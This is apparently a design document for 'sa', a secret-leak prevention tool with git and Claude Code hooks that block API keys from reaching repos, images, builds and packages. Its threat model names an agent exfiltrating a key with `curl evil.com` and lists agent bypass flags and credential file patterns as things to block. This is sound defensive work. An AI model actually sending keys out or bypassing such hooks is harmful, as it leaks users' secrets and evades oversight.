# Design

1. [Threat model](#1-threat-model)
2. [Exits](#2-exits)
3. [Architecture](#3-architecture-v01)
4. [Tech stack](#4-tech-stack)

Decision numbers (D1…) refer to [plan.md](plan.md#decisions).

---

## 1. Threat model

**Assets:** your API keys, tokens and service passwords (OpenAI, Anthropic, GitHub, Stripe, AWS, databases…).

**Leaked** means a key reached a place others (or the public) can read: a GitHub repo, JavaScript served to browsers, a pushed Docker image, deploy configuration, a published package, a PR/issue/gist.
A key on your machine, in `.env`, or in an agent's context is **not** leaked (D5).

### Defended against

| # | Scenario | Example | From |
|---|---|---|---|
| T1 | An agent accidentally sends a key out | Commits `.env`, hardcodes a key and pushes, writes a key into a workflow | v0.1 |
| T2 | Test artifacts contain a key and get committed | HTTP cassettes with the `Authorization` header, snapshots, logs | v0.1 |
| T6 | A key goes out through the GitHub CLI | `gh pr create`, `gh issue`, `gh gist create` content | v0.1 |
| T8 | A human (not the agent) does any of the above | The global git hook also covers manual work | v0.1 |
| T3 | A secret key is bundled into the frontend | `VITE_` / `NEXT_PUBLIC_` variable holding a secret; key in `dist/` or a source map | v0.2 |
| T4 | A key is baked into a Docker image | `ENV API_KEY=…`, `COPY .env`, missing `.dockerignore` | v0.2 |
| T5 | A key sits in deploy / infrastructure config | Kubernetes, Helm, `terraform.tfstate`, CI files | v0.2 |
| T7 | A published package includes secret files | `npm publish` bundling `.env` | v0.2 |

### Not defended against (stated openly)

| Scenario | Note |
|---|---|
| An agent reading keys on the machine | Accepted (D5). Keys pass through the model provider and remain in local transcripts |
| An agent deliberately sending a key over the network (prompt injection, `curl evil.com`) | No network control. Limit damage with spend-capped keys and rotation |
| A **human** running `git push --no-verify` | Users control their own machine. Agents are blocked from doing it |
| Env variables set in a deploy platform's dashboard | Invisible to `sa`; only warned about via public variable names in source |
| Malware with elevated privileges | Out of scope |

### Safety principles for `sa` itself

- **Fail-closed:** a hook that errors, times out, or can't find the binary **blocks**.
- Hooks call the binary by **absolute path**, never via PATH (macOS ships its own `/usr/sbin/sa`).
- The v0.1 vault holds **no key values**, only SHA-256 fingerprints (D14), outside every repo, permissions `600`. Only keys of 16+ characters are accepted, since short values could be guessed back from a fingerprint.
- No command lets an agent bypass checks: false positives are marked only in the web UI (D16).
- The web UI listens only on `127.0.0.1`, with a session token and Host/Origin checks.
- No telemetry.

---

## 2. Exits

Every check uses the same scanner: provider detection rules + fingerprint matching against the vault. A detection is **blocked** (D7). Keys labelled **public** (Stripe `pk_`, Firebase web keys, Supabase anon keys…) are not blocked.

### v0.1 — Git / GitHub

| When | Check |
|---|---|
| pre-commit | Staged content; sensitive file names (`.env`, `*.pem`, `id_rsa`, `*.tfstate`, `credentials*`); `.env*` (except `.env.example`) must be in `.gitignore` |
| pre-push | Every commit about to be pushed (catches keys committed earlier) |
| `gh` (Claude Code hook) | `--body`, `--title` and attached files of `gh pr create`, `gh issue create/comment`, `gh gist create`, `gh release upload` |
| `.github/workflows/` | Hardcoded keys instead of `${{ secrets.X }}` |

**Test artifacts** are scanned at commit time like any file, plus dedicated rules:

| Type | Example paths | Caught |
|---|---|---|
| HTTP cassettes | `cassettes/`, `fixtures/vcr/`, `__recordings__/`, `*.har` | `Authorization`, `x-api-key` headers, `api_key=` in URLs |
| Snapshots | `__snapshots__/`, `*.snap` | Keys inside captured objects |
| Logs, coverage | `*.log`, `coverage/`, `test-results/` | Printed keys |

**Global hook:** `git config --global core.hooksPath` points at `sa`'s hooks, so every repo is protected without per-repo setup.
**Known issue:** husky, lefthook and pre-commit set a repo-level `core.hooksPath`, so git skips the global hook. Mitigation: `sa`'s hook chains to the repo's own hooks; the Claude Code hook still blocks the agent's `git push`; from v0.2, `sa doctor` lists repos that override it.
**No `--no-verify` for agents:** the Claude Code hook blocks git commands with `--no-verify` / `-n` (commit) or `-c core.hooksPath=…`.

### v0.2 — remaining exits (every platform, generic scanning — D8)

| Exit | Checks |
|---|---|
| Web frontend | Public-prefixed variables (`VITE_`, `NEXT_PUBLIC_`, `REACT_APP_`, `NUXT_PUBLIC_`, `PUBLIC_`, `EXPO_PUBLIC_`) holding a secret → block; suspicious names in source (`VITE_*SECRET*`) → warn; build output (`dist/`, `build/`, `.next/static/`, `out/`, `.output/public/`, `*.map`) before deploy |
| Docker | Dockerfile `ENV`/`ARG` with keys, `COPY .env`, `COPY . .` without `.env` in `.dockerignore`; compose `environment:` with hardcoded keys; before `docker push`: `docker image inspect` env and `docker history --no-trunc` |
| Deploy / infra | Kubernetes `kind: Secret` with real data, Helm `values*.yaml`, `*.tfstate*` (always blocked), `*.tfvars`, platform config (`vercel.json`, `netlify.toml`, `wrangler.toml`, `fly.toml`, `railway.json`, `render.yaml`, `firebase.json`, `app.yaml`, `Procfile`, `serverless.yml`), CI files |
| Package publishing | `npm/pnpm/yarn publish`: packed file list (`npm pack --dry-run`) has no `.env*` / `*.pem`, contents have no keys |

### Commands watched by the Claude Code hook

The hook receives every Bash command but **acts only on** these; everything else passes silently. The list lives in config, so adding commands needs no code change.

- **v0.1:** `git commit` · `git push` · `gh pr|issue|gist|release` · any git command with `--no-verify` or `-c core.hooksPath=`
- **v0.2:** `docker push` · `docker buildx … --push` · `kubectl apply` · `helm install|upgrade` · `terraform apply` · `vercel` · `netlify deploy` · `wrangler deploy|publish` · `fly deploy` · `railway up` · `firebase deploy` · `gcloud … deploy` · `aws s3 sync|cp` · `surge` · `gh-pages` · `npm|pnpm|yarn publish`

---

## 3. Architecture (v0.1)

```
                            ┌──────────── binary: sa ─────────────┐
 git commit / push ────────▶│ githook ─┐                          │
 (every repo, global hook)  │          ├─▶ scan ◀── rules.toml    │
 Claude Code (Bash) ───────▶│ cchook  ─┘     ▲                    │
                            │                └── vault (fingerprints, false positives)
 sa import .env ───────────▶│ cli ──────────▶ vault               │
 browser ◀──── http ────────│ ui ──▶ vault, audit                 │
 (127.0.0.1)                └─────────────────────────────────────┘
```

### Components

| Package | Job |
|---|---|
| `scan` | Content in, detections out (file, line, provider, which vault key). Regex rules + fingerprint matching; skips public-labelled keys and false positives |
| `githook` | Global pre-commit and pre-push; chains to the repo's own hooks |
| `cchook` | Reads Claude Code hook JSON, recognises watched commands, returns block or allow |
| `vault` | Key catalog (fingerprints + metadata) and false-positive list |
| `audit` | Append-only log: keys added/removed, every block, every false-positive mark |
| `ui` | Localhost web server + embedded UI |
| `cli` | The commands below |

### Commands

| Command | Job |
|---|---|
| `sa install` | Enable the global git hooks; print instructions for installing the Claude Code plugin |
| `sa import [file…]` | Read `.env*` (default: current directory), detect keys, store their fingerprints |
| `sa ui` | Open the management web UI in the browser |
| `sa hook git <pre-commit\|pre-push>` · `sa hook claude` | Internal, called only by hooks |

There is deliberately no CLI command for false positives (D16).

### Blocking flow

1. You or an agent run `git commit` / `git push` / `gh …`.
2. The hook collects what to scan: staged changes, commits about to be pushed, or the `gh` content.
3. `scan` scans it.
4. Nothing found → exit 0, **print nothing** (0 tokens).
5. Found → **block**, one line per detection:
   `sa: BLOCKED — tests/recording.json:8 contains key openai-prod. Remove it, or mark a false positive in sa ui.`
6. The block is logged and shown in the web UI.

### Fingerprint detection

- The vault stores the **SHA-256** of each key, never the value.
- Scanning splits content into candidate strings (cut at characters that can't be in a key: whitespace, quotes, `=`, `:`), keeps those of 16+ characters, hashes them and looks them up.
- Catches your exact keys, even in formats no regex rule knows.
- Only safe for long random keys, so `sa import` skips values shorter than 16 characters.

### Data

| Path (Linux; macOS uses `~/Library/Application Support/sa`) | Contents |
|---|---|
| `~/.local/share/sa/vault.json` | Per key: name, provider, fingerprint, last 4 characters, public/secret label, date added |
| `~/.local/share/sa/allow.json` | False positives (fingerprint, or rule + path) |
| `~/.local/share/sa/audit.jsonl` | Append-only log |
| `~/.local/share/sa/githooks/` | Global git hook scripts |
| `.sa.toml` (repo root, optional) | Extra ignored paths for that repo |

Paths follow `$XDG_DATA_HOME` / `$XDG_CONFIG_HOME` when set. Files `0600`, directories `0700`; writes go to a temp file, then rename.

### Web UI (`sa ui`)

- `127.0.0.1` only, random port, session token in the URL `#fragment` (never printed), Host/Origin checks, strict CSP, shuts down when the tab closes. No password: the vault holds no key values (D14).
- **Key list:** name, provider, `…last 4`, public/secret label, times blocked; add / remove / relabel.
- **Add key:** the browser hashes the pasted key (Web Crypto) and sends only the fingerprint; the value never leaves the page.
- **Block history:** time, repo, file, line, key; **False positive** button.

### Claude Code plugin

```
plugin/
├── .claude-plugin/plugin.json
└── hooks/
    ├── hooks.json      PreToolUse, matcher "Bash", short timeout
    └── sa-hook         sh wrapper: binary missing or failing → exit 2 (block)
```

No skill, no md in context, no MCP → no fixed token cost.

### Repo layout

```
sa/
├── main.go
├── scan/  githook/  cchook/  vault/  audit/  ui/
├── rules.toml
├── plugin/
├── testdata/
├── Makefile  .mise.toml  go.mod
└── docs/
```

Later: package `exits` and commands `sa scan`, `sa doctor` (v0.2); encrypted key values with a master password and `x/crypto` (v0.3).

---

## 4. Tech stack

Principle: **as few dependencies as possible** — Go standard library unless writing it ourselves would be unsafe (crypto) or pointless (TOML). Every new external library needs a decision entry.

### Languages

| Language | Used for | Share |
|---|---|---|
| **Go 1.27** | The whole `sa` binary | ~85% |
| **POSIX `sh`** | Claude Code hook wrapper (fail-closed), git hook scripts | ~2% |
| **HTML + CSS + JavaScript** | `sa ui` (plain ES modules, no build, no framework, no CDN) | ~13% |

Data formats: TOML (rules, config), JSON/JSONL (vault, log, hook protocol), YAML (CI), Makefile, Markdown.

**No other languages** (Rust, Python, Node, TypeScript): token cost doesn't depend on language, Go starts in ~3 ms, and commit/push time is spent in `git`, not in the scanner. Reconsider only if measurements show a bottleneck.

### Performance targets (p95, measured in CI)

| Case | Target |
|---|---|
| Claude Code hook, non-watched command | < 10 ms |
| Claude Code hook, watched command | < 300 ms |
| pre-commit, typical change (< 1 MB) | < 200 ms |
| Tokens when nothing is blocked | 0 |

Achieved by design: exit early, scan only changes, keyword pre-filter before regexes, lazy regex compilation, cache by git blob hash, silence when nothing is found.

### Choices

| Area | Choice |
|---|---|
| Module / build | `github.com/3ch4j/sa`; `CGO_ENABLED=0`, `-trimpath` → one static binary; Go pinned in `.mise.toml`; `Makefile` (`build`, `test`, `lint`, `install` → `~/.local/bin/sa`) |
| Platforms | Linux (primary) · macOS (must compile) · Windows (after v0.1) |
| External libraries | v0.1: `github.com/BurntSushi/toml` only. v0.3: `golang.org/x/crypto` (Argon2id t=3 m=64 MiB p=4 + XChaCha20-Poly1305) for stored key values |
| CLI | `flag` (standard library) |
| Scanner | `regexp` (RE2, linear time — a bad rule can't hang a hook); `strings.Contains` keyword pre-filter; `rules.toml` embedded with `go:embed`, gitleaks format, ~25 rules taken from gitleaks (MIT, credited) |
| Fingerprints | `crypto/sha256` + `map[string]struct{}`; Web Crypto `crypto.subtle.digest` in the browser |
| Storage | JSON (`encoding/json`) + JSONL log; temp file + `os.Rename` |
| Git / Docker / npm | Call `git`, `docker`, `npm` via `os/exec` (no go-git, no Docker SDK) |
| Hook protocol | `encoding/json` on stdin; block = exit 2 + one line on stderr; allow = exit 0, silent |
| Web | `net/http` (Go 1.22+ router), `embed`; browser opened with `xdg-open` / `open` |
| Debug logging | `log/slog`, only with `SA_DEBUG=1` |
| Tests | `go test` (table-driven); `testdata/` with fake keys, false-positive bait, sample cassettes/snapshots, sample hook JSON; fuzzing from v0.2; UI tested manually in v0.1 |
| Quality | `gofmt`, `go vet`; later `staticcheck`, `govulncheck` |
| CI | v0.1: GitHub Actions build + test + vet on Linux; later macOS |
| Distribution | v0.1: `make install` / `go install`; plugin from the repo's `plugin/` directory. Later: GoReleaser, signed releases, Homebrew/AUR |

### Not used

| Not used | Reason |
|---|---|
| SQLite | Small data; JSON + JSONL needs no library |
| cobra, viper | Too heavy for 4 commands |
| React, Vue, Svelte, TypeScript, esbuild | Small UI; a build step and `node_modules` aren't worth it |
| Docker SDK, go-git | Dozens of packages; calling the CLIs is simpler and faster |
| MCP server | Its schema costs tokens every turn |
| Aho-Corasick library | Not needed at v0.1 scale |
